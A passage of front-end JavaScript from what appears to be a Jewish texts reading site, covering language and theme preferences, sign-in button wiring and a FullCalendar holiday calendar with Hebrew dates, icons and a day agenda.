            // Names (books, parashot, holidays, prayers) for a language other
            // than English come in their own request; the 'shelah:names'
            // listener below redraws once they are here.
            void window.ShelahI18n.loadNames?.(lang);
        }

        // A language's names arrived: draw the page again in it, if it is
        // still the one on screen.
        document.addEventListener('shelah:names', (event) => {
            const lang = /** @type {CustomEvent} */ (event).detail?.lang;
            if (!lang || lang !== displayedLanguage) return;
            toggleLanguage(lang, { auto: true, fromRoute: languageFromRoute });
        });

        // Load saved language preference on page load
        const storedLang = localStorage.getItem('preferredLanguage');
        const languageManuallySet = localStorage.getItem(LANGUAGE_MANUAL_KEY) === '1';
        const shouldForceRegionalHebrew = regionalDefaults.language === 'he' && !languageManuallySet;
        const rawSavedLang = shouldForceRegionalHebrew
            ? 'he'
            : (storedLang || regionalDefaults.language || 'en');

        try {
            const bootPrefs = JSON.parse(localStorage.getItem(APP_PREFS_KEY) || '{}');
            appState.prefs.theme = normalizeThemePreference(bootPrefs.theme || appState.prefs.theme);
            // Silent migration: an old spelling is saved back in its current form.
            if (bootPrefs.theme && bootPrefs.theme !== appState.prefs.theme && typeof bootPrefs === 'object') {
                bootPrefs.theme = appState.prefs.theme;
                localStorage.setItem(APP_PREFS_KEY, JSON.stringify(bootPrefs));
            }
        } catch {
            appState.prefs.theme = normalizeThemePreference(appState.prefs.theme);
        }
        setThemePreference(appState.prefs.theme, { persist: false });

        localStorage.setItem('preferredLanguage', rawSavedLang);
        const savedLang = siteLanguage(rawSavedLang);
        // A link's ?lang= is this load's language (the head script painted
        // it already); hydrateRoute's display keys would only switch to it
        // after a first render in the saved one.
        // (The router module isn't loaded yet; ?lang= is a plain query key.)
        const linkLang = new URLSearchParams(window.location.search).get('lang');
        if (linkLang && siteLanguage(linkLang) === linkLang) toggleLanguage(linkLang, { auto: true, fromRoute: true });
        else toggleLanguage(savedLang, { auto: true });

        if (signInBtn) {
            // A real link (/signin works in a new tab or without scripts); a plain
            // click opens the window in place instead.
            signInBtn.addEventListener('click', (event) => {
                if (isModifiedClick(event)) return;
                event.preventDefault();
                void handleSignIn();
            });
        }

        if (userProfileSignOutAction) {
            userProfileSignOutAction.addEventListener('click', () => {
                closeUserProfileMenu();
                void handleSignOut();
            });
        }

        if (userProfileLink) {
            userProfileLink.addEventListener('click', async (e) => {
                e.preventDefault();
                await openClerkUserProfile('profile');
            });
        }

        const userProfilePrivacyDataAction = document.getElementById('userProfilePrivacyDataAction');
        if (userProfilePrivacyDataAction) {
            userProfilePrivacyDataAction.addEventListener('click', () => {
                openPrivacyDataModal();
            });
        }

        // initClerkAuth() needs window.Clerk, set by the deferred SDK script
        // tag above -- deferred scripts run right before DOMContentLoaded,
        // after all parsing that precedes them. This inline script executes
        // immediately as the parser reaches it, which on a page this size is
        // well before that point, so a bare call here loses the race almost
        // every time (window.Clerk still undefined) and initClerkAuth() has
        // no retry -- it just logs a warning and leaves the account button
        // permanently hidden. Deferring the call to DOMContentLoaded
        // guarantees the SDK script has already run by the time it fires.
        document.addEventListener('DOMContentLoaded', () => {
            if (!isClerkConfigured() || clerkNeededAtLoad()) {
                void ensureClerk();
                return;
            }
            // Nobody can be signed in without Clerk's cookie: show the Sign in
            // button now, and fetch Clerk when someone reaches for the account.
            void refreshAuthUi();
            const warmClerk = () => { void ensureClerk(); };
            ['pointerenter', 'focusin', 'touchstart'].forEach((type) => {
                authControls?.addEventListener(type, warmClerk, { once: true, passive: true });
            });
        });

        let holidaysCalendar = null;
        let _calendarDidMount = false; // crossfade: skip animation on initial render
        let calendarSelectedKey = null; // 'YYYY-MM-DD' of the day shown in the agenda
        let calendarDayKinds = new Map(); // 'YYYY-MM-DD' -> 'holiday' | 'shabbat'

        // One request per year for the page's lifetime. The first open used to
        // wait on this fetch (grid drawn, then events popping in a beat later);
        // prefetching it on idle / on intent means the grid renders with its
        // events already in hand, and paging months is a cache hit.
        const calendarHolidayCache = new Map(); // year -> Promise<event[]>
        // The server prefixes titles with an emoji marker (🕍 Parashat …, 🌙 Rosh
        // Chodesh …). The UI draws those as Phosphor icons instead: strip the
        // emoji from the title and remember which icon it stood for.
        const CAL_EMOJI_ICONS = [
            ['🌅', 'sun-horizon'], ['🌇', 'sun-horizon'], ['🌃', 'moon-stars'],
            ['🕍', 'synagogue'], ['🌙', 'moon'], ['🕎', 'flame'], ['🕯', 'flame'],
            ['🔥', 'fire'], ['🇮🇱', 'flag'], ['⛰', 'mountains'], ['🌸', 'flower'],
            ['🌿', 'leaf'], ['🍋', 'leaf'], ['⏳', 'hourglass'],
        ];
        const CAL_ICON_PATHS = {
            'sun-horizon': PHOSPHOR_PATHS['sun-horizon'],
            'moon-stars': PHOSPHOR_PATHS['moon-stars'],
            'synagogue': PHOSPHOR_PATHS['synagogue'],
            'moon': PHOSPHOR_PATHS['moon'],
            'flame': PHOSPHOR_PATHS['flame'],
            'fire': PHOSPHOR_PATHS['fire'],
            'flag': PHOSPHOR_PATHS['flag'],
            'mountains': PHOSPHOR_PATHS['mountains'],
            'flower': PHOSPHOR_PATHS['flower'],
            'leaf': PHOSPHOR_PATHS['leaf'],
            'hourglass': PHOSPHOR_PATHS['hourglass'],
            'star-of-david': PHOSPHOR_PATHS['star-of-david'],
        };
        function splitCalendarEmoji(rawTitle) {
            const raw = String(rawTitle || '');
            const prefix = (/^[^\p{L}\p{N}]+/u.exec(raw) || [''])[0];
            if (!prefix.trim()) return { title: raw.trim(), icon: null };
            const hit = CAL_EMOJI_ICONS.find(([emoji]) => prefix.includes(emoji));
            return { title: raw.slice(prefix.length).trim(), icon: hit ? hit[1] : 'star-of-david' };
        }
        function calendarIconEl(name) {
            const d = CAL_ICON_PATHS[name];
            if (!d) return null;
            const ns = 'http://www.w3.org/2000/svg';
            const svg = document.createElementNS(ns, 'svg');
            svg.setAttribute('viewBox', '0 0 256 256');
            svg.setAttribute('fill', 'currentColor');
            svg.setAttribute('aria-hidden', 'true');
            svg.setAttribute('class', 'cal-event-icon');
            const path = document.createElementNS(ns, 'path');
            path.setAttribute('d', d);
            svg.appendChild(path);
            return svg;
        }

        function fetchCalendarHolidays(year) {
            if (!calendarHolidayCache.has(year)) {
                const request = regionFetch(`/api/holidays?year=${year}`)
                    .then((r) => {
                        if (!r.ok) throw new Error(`HTTP ${r.status}`);
                        return r.json();
                    })
                    .then((data) => {
                        const items = Array.isArray(data) ? data : (data.items || []);
                        // FullCalendar only exposes non-standard fields via
                        // extendedProps when they're nested there in the source
                        // data — a bare top-level `category` is silently dropped,
                        // not auto-promoted, so eventClass never saw it.
                        return items.map((item) => {
                            const { title, icon } = splitCalendarEmoji(item.title);
                            return {
                                ...item,
                                title,
                                extendedProps: { ...item.extendedProps, category: item.category, detail: item.detail || {}, icon },
                            };
                        });
                    });
                // A failed year may be retried on the next open.
                request.catch(() => calendarHolidayCache.delete(year));
                calendarHolidayCache.set(year, request);
            }
            return calendarHolidayCache.get(year);
        }

        function prefetchCalendar() {
            fetchCalendarHolidays(new Date().getFullYear()).catch(() => {});
        }

        (function wireCalendarPrefetch() {
            const btn = document.querySelector('.home-calendar-btn');
            const warm = () => {
                prefetchCalendar();
                void window.ShelahLibs?.load('fullcalendar');
            };
            ['pointerenter', 'focus', 'touchstart'].forEach((type) => {
                btn?.addEventListener(type, warm, { once: true, passive: true });
            });
            // A touchstart is too late on a phone: the library still has to
            // download and parse inside the tap, and the first open froze for
            // ~300ms on a throttled phone. Once the button is on screen, warm it
            // in idle time instead -- visitors who never scroll to it pay nothing.
            if (btn && 'IntersectionObserver' in window && !window.ShelahSlowNet?.()) {
                const seen = new IntersectionObserver((entries) => {
                    if (!entries.some((entry) => entry.isIntersecting)) return;
                    seen.disconnect();
                    const idle = window.requestIdleCallback || ((fn) => window.setTimeout(fn, 1200));
                    idle(warm, { timeout: 4000 });
                });
                seen.observe(btn);
            }
        })();

        // Hebcal files every festival, fast, minor and modern day under the one
        // category 'holiday' and says which in detail.subcat -- so colour by the
        // subcat (Shabbat Shuva green, a fast grey, Yom Kippur red) rather than
        // painting all of them holiday-red.
        function calendarVisualCategory(props = {}) {
            const cat = props.category || 'default';
            const sub = String(props.detail?.subcat || '').toLowerCase();
            return cat === 'holiday' && sub ? sub : cat;
        }

        // Holidays red, Shabbat and parashah days green (a Yom Tov on Shabbat
        // stays red). Every Saturday is Shabbat even before events arrive.
        const CAL_HOLIDAY_CATEGORIES = new Set(['major']);
        const CAL_SHABBAT_CATEGORIES = new Set(['shabbat', 'parashat']);
        function computeCalendarDayKinds() {
            const kinds = new Map();
            (holidaysCalendar?.getEvents() || []).forEach((ev) => {
                const cat = calendarVisualCategory(ev.extendedProps);
                let kind = null;
                if (CAL_HOLIDAY_CATEGORIES.has(cat)) kind = 'holiday';
                else if (CAL_SHABBAT_CATEGORIES.has(cat)) kind = 'shabbat';
                if (!kind || !ev.start) return;
                const day = new Date(ev.start);
                do {
                    const key = calendarDateKey(day);
                    if (kinds.get(key) !== 'holiday') kinds.set(key, kind);
                    day.setDate(day.getDate() + 1);
                } while (ev.end && day < ev.end);
            });
            calendarDayKinds = kinds;
        }

        function applyCalendarDayKind(cell) {
            const key = cell?.dataset?.date;
            if (!key) return;
            const kind = calendarDayKinds.get(key) || (cell.classList.contains('fc-day-sat') ? 'shabbat' : null);
            cell.classList.toggle('cal-day-holiday', kind === 'holiday');
            cell.classList.toggle('cal-day-shabbat', kind === 'shabbat');
        }

        function markCalendarDayKinds() {
            document.getElementById('calendar')
                ?.querySelectorAll('.fc-daygrid-day[data-date]')
                .forEach(applyCalendarDayKind);
        }

        function calendarDateKey(d) {
            const pad = (n) => String(n).padStart(2, '0');
            return `${d.getFullYear()}-${pad(d.getMonth() + 1)}-${pad(d.getDate())}`;
        }

        function calendarEventsOn(key) {
            if (!holidaysCalendar) return [];
            return holidaysCalendar.getEvents().filter((ev) => {
                const start = calendarDateKey(ev.start);
                // FullCalendar's end is exclusive; single-day events have none.
                const end = ev.end ? calendarDateKey(ev.end) : null;
                return end ? (start <= key && key < end) : start === key;
            });
        }

        // Highlights the selected day cell. Applied straight to the DOM (and from
        // dayCellDidMount) so month changes and re-renders never lose it; the outline
        // in calendar.css keeps the state visible without relying on colour alone.
        function markCalendarSelectedDay() {
            const calendarEl = document.getElementById('calendar');
            if (!calendarEl) return;
            calendarEl.querySelectorAll('.cal-day-selected').forEach((el) => el.classList.remove('cal-day-selected'));
            if (!calendarSelectedKey) return;
            calendarEl.querySelector(`.fc-daygrid-day[data-date="${calendarSelectedKey}"]`)?.classList.add('cal-day-selected');
        }

        // Plain-object view of a FullCalendar event for the detail card
        // (static/js/calendar-detail.js), so that module never touches FullCalendar.
        function calendarPlainEvent(ev) {
            return {
                key: calendarDateKey(ev.start),
                title: ev.title,
                category: ev.extendedProps.category || 'default',
                detail: ev.extendedProps.detail || {},
            };
        }

        // Opens the Apple-style detail card (popover on desktop, sheet on phones)
        // for a day, or straight to `focusEvent` when a specific event was tapped.
        function openCalendarDetail(anchor, key, focusEvent = null) {
            if (!window.ShelahCalendarDetail || !anchor || !holidaysCalendar) return;
            const events = calendarEventsOn(key).map(calendarPlainEvent);
            const tapped = focusEvent
                ? (events.find((e) => e.title === focusEvent.title) ?? calendarPlainEvent(focusEvent))
                : null;
            window.ShelahCalendarDetail.open({
                anchor,
                dateKey: key,
                events,
                allEvents: holidaysCalendar.getEvents().map(calendarPlainEvent),
                event: tapped,
                lang: getCurrentLanguage(),
                // Hebcal's English titles, in the language on screen.
                titleName: translateHolidayName,
                // Where the zmanim panel is set, so the card can show real clock times.
                location: window.ShelahModules?.getZmanimLocation?.() ?? null,
                // Tapping a reading (Torah / Haftarah / Maftir) opens that text in the reader.
                openText: openCalendarText,
                bookName: (book) => (isHebrewMode() ? getHebrewBookDisplayName(book) : ownNameOr(book)),
            });
        }

        // Leave the calendar (a modal dialog above the reader; closing it closes the card
        // too) and open the text.
        async function openCalendarText(ref) {
            await window.closeCalendarModal();
            void readText(ref);
        }

        function renderCalendarAgenda() {
            const section = document.getElementById('calendarAgenda');
            const list = document.getElementById('calendarAgendaList');
            const heading = document.getElementById('calendarAgendaHeading');
            const hebrew = document.getElementById('calendarAgendaHebrew');
            if (!section || !list || !heading || !calendarSelectedKey) return;

            const [y, m, d] = calendarSelectedKey.split('-').map(Number);
            const date = new Date(y, m - 1, d);
            const intlLocale = { en: 'en-US', he: 'he-IL' }[getCurrentLanguage()] || getCurrentLanguage();
            heading.textContent = new Intl.DateTimeFormat(intlLocale, {
                weekday: 'long', month: 'long', day: 'numeric',
            }).format(date);
            try {
                // "י״ד בתשרי תשפ״ז", not Intl's "14 בתשרי 5787".
                hebrew.textContent = new Intl.DateTimeFormat('he-u-ca-hebrew', {
                    day: 'numeric', month: 'long', year: 'numeric',
                }).formatToParts(date)
                    .map((part) => (part.type === 'day' || part.type === 'year' ? hebrewNumber(part.value) : part.value))
                    .join('');
            } catch {
                hebrew.textContent = '';
            }
            hebrew.hidden = !hebrew.textContent;

            const events = calendarEventsOn(calendarSelectedKey);
            list.replaceChildren();
            if (!events.length) {
                const empty = document.createElement('li');
                empty.className = 'cal-agenda-empty';
                empty.textContent = t('shell.no_holidays_or_special_days');
                list.appendChild(empty);
            } else {
                events.forEach((ev) => {
                    const li = document.createElement('li');
                    li.className = `cal-agenda-item cal-cat-${calendarVisualCategory(ev.extendedProps)}`;
                    const swatch = document.createElement('span');
                    swatch.className = 'cal-agenda-swatch';
                    swatch.setAttribute('aria-hidden', 'true');
                    const name = document.createElement('span');
                    name.className = 'cal-agenda-title';
                    name.textContent = translateHolidayName(ev.title);
                    // A real <button>: keyboard/AT users can open the same detail card.
                    const btn = document.createElement('button');
                    btn.type = 'button';
                    btn.className = 'cal-agenda-btn';
                    const icon = calendarIconEl(ev.extendedProps.icon);
                    btn.append(...[swatch, icon, name].filter(Boolean));
                    btn.addEventListener('click', () => openCalendarDetail(li, calendarSelectedKey, ev));
                    li.classList.add('is-actionable');
                    li.appendChild(btn);
                    list.appendChild(li);
                });
            }
            section.hidden = false;
        }

        function selectCalendarDay(key, { scroll = false, pushUrl = false } = {}) {
            calendarSelectedKey = key;
            markCalendarSelectedDay();
            renderCalendarAgenda();
            if (scroll) {
                document.getElementById('calendarAgenda')?.scrollIntoView({ behavior: scrollBehavior(), block: 'nearest' });
            }
            // Only an explicit user pick (dateClick/eventClick) writes to the
            // URL -- datesSet's auto-reselect on month pagination must not,
            // or paging through months would spam history entries.
            if (pushUrl) {
                window.ShelahRouter?.pushRoute({ date: key }, { replace: true });
            }
        }

        // Self-recovery for the holidays calendar's events fetch: a
        // failed month fetch used to leave the grid showing no events with
        // no indication anything went wrong. One automatic retry, then a
        // visible retry control so it never gets permanently stuck.
        let calendarRetryAttempted = false;

        function clearCalendarLoadError() {
            const el = document.getElementById('calendarLoadError');
            if (!el) return;
            el.classList.add('hidden');
            el.textContent = '';
        }

        function showCalendarLoadError() {
            const el = document.getElementById('calendarLoadError');
            if (!el) return;
            el.classList.remove('hidden');
            el.textContent = '';

            const msg = document.createElement('span');
            msg.textContent = t('shell.couldnt_load_this_months_holidays');

            const retryBtn = document.createElement('button');
            retryBtn.type = 'button';
            retryBtn.className = 'underline font-semibold ms-1';
            retryBtn.textContent = t('shell.retry');
            retryBtn.addEventListener('click', () => {
                calendarRetryAttempted = false;
                clearCalendarLoadError();
                if (holidaysCalendar) holidaysCalendar.refetchEvents();
                else ensureCalendarLibrary();
            });

            el.append(msg, retryBtn);
        }

        // FullCalendar 7 renders hashed class names only; these hooks put back
        // the v6 names calendar.css and the code here select on.
        const CALENDAR_WEEKDAY_CLASSES = ['sun', 'mon', 'tue', 'wed', 'thu', 'fri', 'sat'];
        const CALENDAR_CLASS_HOOKS = {
            class: 'fc',
            viewClass: 'fc-view',
            toolbarClass: 'fc-toolbar',
            toolbarTitleClass: 'fc-toolbar-title',
            buttonGroupClass: 'fc-button-group',
            buttonClass: (info) => [
                'fc-button fc-button-primary',
                `fc-${info.name}-button`,
                info.isSelected ? 'fc-button-active' : '',
            ].join(' ').trim(),
            dayHeaderClass: 'fc-col-header-cell',
            dayHeaderInnerClass: 'fc-col-header-cell-cushion',
            // Markers are UTC midnights, so the weekday is the UTC one. The day
            // kind and selection are here too: v7 rebuilds a cell's class list
            // on every re-render (a language switch, say), which wiped the
            // classes applyCalendarDayKind / markCalendarSelectedDay add by hand.
            dayCellClass: (info) => {
                const dow = info.date.getUTCDay();
                const key = info.date.toISOString().slice(0, 10);
                const kind = calendarDayKinds.get(key) || (dow === 6 ? 'shabbat' : null);
                return [
                    'fc-daygrid-day',
                    `fc-day-${CALENDAR_WEEKDAY_CLASSES[dow]}`,
                    info.isToday ? 'fc-day-today' : '',
                    info.isOther ? 'fc-day-other' : '',
                    kind ? `cal-day-${kind}` : '',
                    key === calendarSelectedKey ? 'cal-day-selected' : '',
                ].filter(Boolean).join(' ');
            },
            dayCellTopClass: 'fc-daygrid-day-top',
            dayCellTopInnerClass: 'fc-daygrid-day-number',
            // Backend sends a fixed inline `color` per event (theme-agnostic) plus
            // a `category`; deriving a class from category lets dark-mode CSS
            // recolor events per-category instead of flattening them all to one gray.
            eventClass: (arg) => `fc-event fc-daygrid-event cal-cat-${calendarVisualCategory(arg.event.extendedProps)}`,
            eventInnerClass: 'fc-event-main',
            eventTitleClass: 'fc-event-title',
            popoverClass: 'fc-popover',
        };

        function calendarLanguageOptions() {
            const lang = getCurrentLanguage();
            return {
                direction: window.ShelahI18n.direction(lang),
                // The global build carries no locale files, but a bare code
                // makes its dates (the visually hidden day labels, weekday
                // names) go through Intl in the language on screen; its own
                // words ("Week 49") are set below.
                locale: lang,
                weekTextLong: t('shell.calendar_week'),
                weekTextShort: t('shell.calendar_week_short'),
                todayText: t('shell.calendar_today'),
                prevHint: t('shell.calendar_previous_month'),
                nextHint: t('shell.calendar_next_month'),
                todayHint: t('shell.calendar_go_to_today'),
            };
        }

        // v7 sizes every week row from the grid's width (width / aspectRatio / 6),
        // so phones get a taller ratio to keep v6's roomy rows.
        const calendarPhoneQuery = window.matchMedia?.('(max-width: 640px)');
        function calendarAspectRatio() {
            return calendarPhoneQuery?.matches ? 0.75 : 1.7;
        }
        calendarPhoneQuery?.addEventListener?.('change', () => {
            holidaysCalendar?.setOption('aspectRatio', calendarAspectRatio());
        });

        // Grid direction, weekday headers and the month title follow the
        // reader's language; called on a language switch even while closed.
        function syncCalendarLanguage() {
            if (!holidaysCalendar) return;
            const options = calendarLanguageOptions();
            Object.entries(options).forEach(([key, value]) => holidaysCalendar.setOption(key, value));
            holidaysCalendar.render();
        }

        // The day a link or a holiday name asked the calendar to open on before
        // FullCalendar had loaded (gotoCalendarDate).
        let calendarGotoDate = null;

        function gotoCalendarDate(date) {
            if (!holidaysCalendar) {
                calendarGotoDate = date;
                return;
            }
            try { holidaysCalendar.gotoDate(date); } catch { /* pre-render guard */ }
        }

        // FullCalendar comes from window.ShelahLibs (index.html's head) the first
        // time the calendar is wanted; the button's hover/focus/touch starts that
        // early (wireCalendarPrefetch). Builds the calendar once it is there.
        function ensureCalendarLibrary() {
            if (holidaysCalendar) return;
            const calendarEl = document.getElementById('calendar');
            if (window.FullCalendar || !window.ShelahLibs) {
                ensureCalendarReady();
                return;
            }
            calendarEl?.setAttribute('aria-busy', 'true');
            void window.ShelahLibs.load('fullcalendar').then((loaded) => {
                calendarEl?.setAttribute('aria-busy', 'false');
                if (!loaded) {
                    showCalendarLoadError();
                    return;
                }
                ensureCalendarReady();
                if (/** @type {HTMLDialogElement | null} */ (document.getElementById('calendarModal'))?.open) {
                    markCalendarDayKinds();
                    if (calendarSelectedKey) renderCalendarAgenda();
                }
            });
        }

        // Hebrew dates for the month grid. A cell's date is a UTC-midnight marker
        // (see dayHeaderContent), so it is formatted in UTC. Hebrew numerals in
        // Hebrew mode, plain digits otherwise; the month name follows the language.
        function calendarHebrewFormatter(options) {
            const lang = getCurrentLanguage();
            try {
                return new Intl.DateTimeFormat(`${lang}-u-ca-hebrew`, { timeZone: 'UTC', ...options });
            } catch {
                return null;
            }
        }

        // A Hebrew-calendar date as text: the month in the spelling the rest
        // of the site uses (names.json, as the header's date does, not Intl's
        // own transliteration) and no era ("AM", or "ص" in Arabic, which reads
        // as "morning").
        function hebrewDateParts(fmt, date) {
            let englishMonth = null;
            if (otherLanguage()) {
                try {
                    englishMonth = new Intl.DateTimeFormat('en-u-ca-hebrew', { timeZone: 'UTC', month: 'long' }).format(date);
                } catch { /* engine without the Hebrew calendar */ }
            }
            return fmt.formatToParts(date)
                .filter((part) => part.type !== 'era')
                .map((part) => (part.type === 'month' && englishMonth ? { ...part, value: ownMonthName(englishMonth) || part.value } : part));
        }

        function hebrewDateText(fmt, date) {
            return hebrewDateParts(fmt, date).map((part) => part.value).join('').replace(/\s+/g, ' ').trim();
        }

        function calendarCellHebrew(date) {
            const fmt = calendarHebrewFormatter({ day: 'numeric', month: 'short' });
            if (!fmt) return '';
            const parts = hebrewDateParts(fmt, date);
            const day = parts.find((p) => p.type === 'day')?.value || '';
            // The 1st of a Hebrew month names the month; other days show the day only.
            if (day === '1' || day === 'א׳') return parts.filter((p) => p.type === 'day' || p.type === 'month').map((p) => p.value).join(' ');
            return day;
        }

        function calendarHebrewSpan(start, endExclusive) {
            const fmtMonth = calendarHebrewFormatter({ month: 'long' });
            const fmtFull = calendarHebrewFormatter({ month: 'long', year: 'numeric' });
            if (!fmtMonth || !fmtFull) return '';
            const last = new Date(endExclusive.getTime() - 86400000);
            const a = fmtFull.formatToParts(start);
            const b = fmtFull.formatToParts(last);
            const year = (parts) => parts.find((p) => p.type === 'year')?.value;
            const full = (date) => hebrewDateText(fmtFull, date);
            if (full(start) === full(last)) return full(start);
            if (year(a) === year(b)) return `${hebrewDateText(fmtMonth, start)} - ${full(last)}`;
            return `${full(start)} - ${full(last)}`;
        }

        function ensureCalendarReady() {
            if (holidaysCalendar || !window.FullCalendar) return;
            const calendarEl = document.getElementById('calendar');
            holidaysCalendar = new FullCalendar.Calendar(calendarEl, {
                initialView: 'dayGridMonth',
                ...(calendarGotoDate ? { initialDate: calendarGotoDate } : {}),
                ...calendarLanguageOptions(),
                // FullCalendar 7 shows no toolbar unless asked; this is v6's default.
                headerToolbar: { start: 'title', end: 'today prev,next' },
                ...CALENDAR_CLASS_HOOKS,
                // FullCalendar's global build ships English only; these read
                // the language at render time, so a language switch re-renders
                // them (syncCalendarLanguage).
                // arg.date is a UTC-midnight marker, so formatting it in local
                // time west of UTC names the day before: go by its UTC weekday
                // instead (4 Jan 2026 was a Sunday).
                dayHeaderContent: (arg) => new Intl.DateTimeFormat(getCurrentLanguage(), { weekday: 'short', timeZone: 'UTC' })
                    .format(new Date(Date.UTC(2026, 0, 4 + arg.date.getUTCDay()))),
                titleFormat: (arg) => new Intl.DateTimeFormat(getCurrentLanguage(), { month: 'long', year: 'numeric' })
                    .format(new Date(arg.date.year, arg.date.month, 1)),
                // Busy while a month's holidays are on their way (audit §6).
                loading: (isLoading) => calendarEl.setAttribute('aria-busy', isLoading ? 'true' : 'false'),
                events: function (fetchInfo, successCallback, failureCallback) {
                    // A month grid can straddle two years (late Dec / early Jan).
                    const years = new Set([
                        fetchInfo.start.getFullYear(),
                        new Date(fetchInfo.end.getTime() - 1).getFullYear(),
                    ]);
                    // fetchCalendarHolidays() drops a failed year from its cache,
                    // so the refetch below really goes back to the network.
                    Promise.all([...years].map(fetchCalendarHolidays))
                        .then((lists) => {
                            calendarRetryAttempted = false;
                            clearCalendarLoadError();
                            successCallback(lists.flat());
                        })
                        .catch((e) => {
                            if (!calendarRetryAttempted) {
                                calendarRetryAttempted = true;
                                window.setTimeout(() => holidaysCalendar?.refetchEvents(), 3000);
                            } else {
                                showCalendarLoadError();
                            }
                            failureCallback(e);
                        });
                },
                datesSet: function (info) {
                    window.ShelahCalendarDetail?.close({ immediate: true });
                    const titleEl = calendarEl.querySelector('.fc-toolbar-title');
                    // The month's own days, not the grid's leading/trailing weeks.
                    const [shownYear, shownMonth] = calendarDateKey(info.view.currentStart).split('-').map(Number);
                    const span = calendarHebrewSpan(
                        new Date(Date.UTC(shownYear, shownMonth - 1, 1)),
                        new Date(Date.UTC(shownYear, shownMonth, 1)),
                    );
                    if (titleEl) {
                        if (span) titleEl.dataset.hebrewSpan = span;
                        else delete titleEl.dataset.hebrewSpan;
                    }
                    markCalendarDayKinds();
                    // Near a year boundary, warm the neighbouring year so paging
                    // across Dec/Jan is a cache hit too.
                    const shown = info.view.currentStart;
                    let neighbour = null;
                    if (shown.getMonth() === 0) neighbour = shown.getFullYear() - 1;
                    else if (shown.getMonth() >= 10) neighbour = shown.getFullYear() + 1;
                    if (neighbour) fetchCalendarHolidays(neighbour).catch(() => {});
                    if (_calendarDidMount && window.ShelahMotion) {
                        const harness = calendarEl.querySelector('.fc-view');
                        if (harness) window.ShelahMotion.animateIn(harness, { y: 6 });
                    }
                    _calendarDidMount = true;
                    // Keep the agenda on a day inside the visible month: keep the current
                    // pick if it is still in this month, else today, else the 1st.
                    const monthStart = info.view.currentStart;
                    const inMonth = (key) => key?.slice(0, 7) === calendarDateKey(monthStart).slice(0, 7);
                    const todayKey = calendarDateKey(new Date());
                    let dayKey = calendarDateKey(monthStart);
                    if (inMonth(calendarSelectedKey)) dayKey = calendarSelectedKey;
                    else if (inMonth(todayKey)) dayKey = todayKey;
                    selectCalendarDay(dayKey);
                },
                // Events arrive asynchronously; refresh the agenda when they land.
                eventsSet: function () {
                    computeCalendarDayKinds();
                    markCalendarDayKinds();
                    if (calendarSelectedKey) renderCalendarAgenda();
                },
                dateClick: function (info) {
                    const key = info.dateStr.slice(0, 10);
                    selectCalendarDay(key, { pushUrl: true });
                    openCalendarDetail(info.dayEl, key);
                },
                eventClick: function (info) {
                    info.jsEvent.preventDefault();
                    const key = calendarDateKey(info.event.start);
                    selectCalendarDay(key, { pushUrl: true });
                    openCalendarDetail(info.el, key, info.event);
                },
                // Localize the holiday name shown in month-grid chips (backend sends English only).
                // The label has its own span so phones can show the chip as its icon alone
                // (calendar.css); the full name stays in the agenda, tooltip and accessible name.
                // A counted Chanukah night ("Chanukah: 3 Candles") is cut to "Chanukah 3"
                // in the chip, so the number survives the chip's ellipsis; the full
                // title stays in the tooltip, the agenda and the day card.
                eventContent: function (arg) {
                    const title = arg.event.title;
                    const counted = /^(.+?):\s*(\d+)\s+Candles?$/i.exec(title);
                    const night = counted && getCurrentLanguage() === 'he' ? hebrewNumber(counted[2]) : counted?.[2];
                    const label = counted ? `${translateHolidayName(counted[1])} ${night}` : translateHolidayName(title);
                    return { html: `<span class="cal-event-label">${escapeHtml(label)}</span>` };
                },
                // Chips are ellipsised on phones; the native tooltip gives the full name on hover.
                eventDidMount: function (info) {
                    info.el.title = translateHolidayName(info.event.title);
                    const icon = calendarIconEl(info.event.extendedProps.icon);
                    // eventContent above fills the inner wrapper (eventInnerClass).
                    const slot = info.el.querySelector('.fc-event-main');
                    if (icon && slot) slot.prepend(icon);
                },
                dayCellDidMount: function (info) {
                    const top = info.el.querySelector('.fc-daygrid-day-top');
                    const dayKey = info.el.dataset.date || calendarDateKey(info.date);
                    const [y, m, d] = dayKey.split('-').map(Number);
                    const hebrew = top && calendarCellHebrew(new Date(Date.UTC(y, m - 1, d)));
                    if (hebrew && !top.querySelector('.cal-cell-hebrew')) {
                        const tag = document.createElement('span');
                        tag.className = 'cal-cell-hebrew';
                        tag.setAttribute('aria-hidden', 'true');
                        if (getCurrentLanguage() === 'he') tag.lang = 'he';
                        tag.textContent = hebrew;
                        top.prepend(tag);
                    }
                    if (calendarSelectedKey && info.el.dataset.date === calendarSelectedKey) {
                        info.el.classList.add('cal-day-selected');
                    }
                    applyCalendarDayKind(info.el);
                },
                eventColor: '#14284a',
                // A row grows past its aspect-ratio height to fit its chips; with
                // dayMaxEvents on, v7 folds them into "+1" links instead.
                dayMaxEvents: false,
                height: 'auto',
                aspectRatio: calendarAspectRatio()
            });
            calendarGotoDate = null;
            holidaysCalendar.render();
            document.getElementById('calendarModal')?.setAttribute('data-calendar-built', '1');
        }

        // Opening the calendar is a history entry of its own (audit U-15,
        // Q6), so a phone's Back closes it: ?date=<the day it opens on>,
        // marked as the calendar overlay. A link or Back/Forward opening it
        // (hydrateCalendarDate) is already on that entry.
        let calendarClosing = null;
        // The control that opened the calendar, when it was one of its buttons:
        // the window grows out of it and folds back into it (motion.js origin).
        // Recorded in the capture phase, before actions.js runs the handler.
        let calendarTrigger = null;
        document.addEventListener('click', (event) => {
            const target = /** @type {Element | null} */ (event.target instanceof Element ? event.target : null);
            calendarTrigger = target?.closest('[data-onclick="openCalendarModal"]') ?? null;
        }, true);

        window.openCalendarModal = function ({ fromRoute = false } = {}) {
            const modal = /** @type {HTMLDialogElement | null} */ (document.getElementById('calendarModal'));
            const card = modal.querySelector(':scope > div');
            calendarClosing = null;
            if (!fromRoute && !modal.open && !window.ShelahRouter?.readRoute().date) {
                window.ShelahRouter?.pushRoute({ date: calendarSelectedKey || calendarDateKey(new Date()) }, { overlay: 'calendar' });
            }
            prefetchCalendar();
            // Un-hidden before showModal() so focus can move into the dialog.
            modal.classList.remove('hidden');
            modal.showModal();
            const calScroller = modal.querySelector('.overflow-y-auto');
            if (calScroller) calScroller.scrollTop = 0; // reopen at the top, not wherever it was closed
            // FullCalendar sizes its tables from getBoundingClientRect(), so it
            // must measure the card at rest -- before the entrance puts a scale
            // on it. Measuring mid-entrance (the old 80ms timer) left the grid
            // a fraction of the card's width until something else re-laid it out.
            if (card) card.style.transform = 'none';
            // The first build of the grid is the expensive part (~300-400ms on a
            // throttled phone): done here it froze the tap before the window
            // appeared. On a first open the window comes up at once and the grid
            // is built right after its entrance settles -- at rest, so FullCalendar
